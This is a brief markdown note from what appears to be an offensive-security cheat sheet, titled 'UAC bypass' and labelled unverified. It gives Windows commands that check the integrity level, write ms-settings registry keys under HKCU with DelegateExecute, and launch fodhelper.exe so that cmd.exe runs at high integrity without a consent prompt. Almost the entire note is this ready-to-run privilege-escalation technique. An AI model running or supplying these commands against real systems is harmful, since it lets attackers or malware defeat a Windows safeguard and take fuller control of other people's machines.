---
title: UAC bypass
description: Move from medium to high integrity when the user is already an administrator.
status: unverified
origin: privilege-escalation/windows-privesc.md §7
related:
  - windows-privilege-escalation/token-privileges
---

```cmd
whoami /groups | findstr /i "Label"          # Medium vs High integrity
# fodhelper, computerdefaults, sdclt, eventvwr, etc. — use UACME or:
reg add HKCU\Software\Classes\ms-settings\Shell\Open\command /d "cmd.exe" /f
reg add HKCU\Software\Classes\ms-settings\Shell\Open\command /v DelegateExecute /f
start fodhelper.exe
```
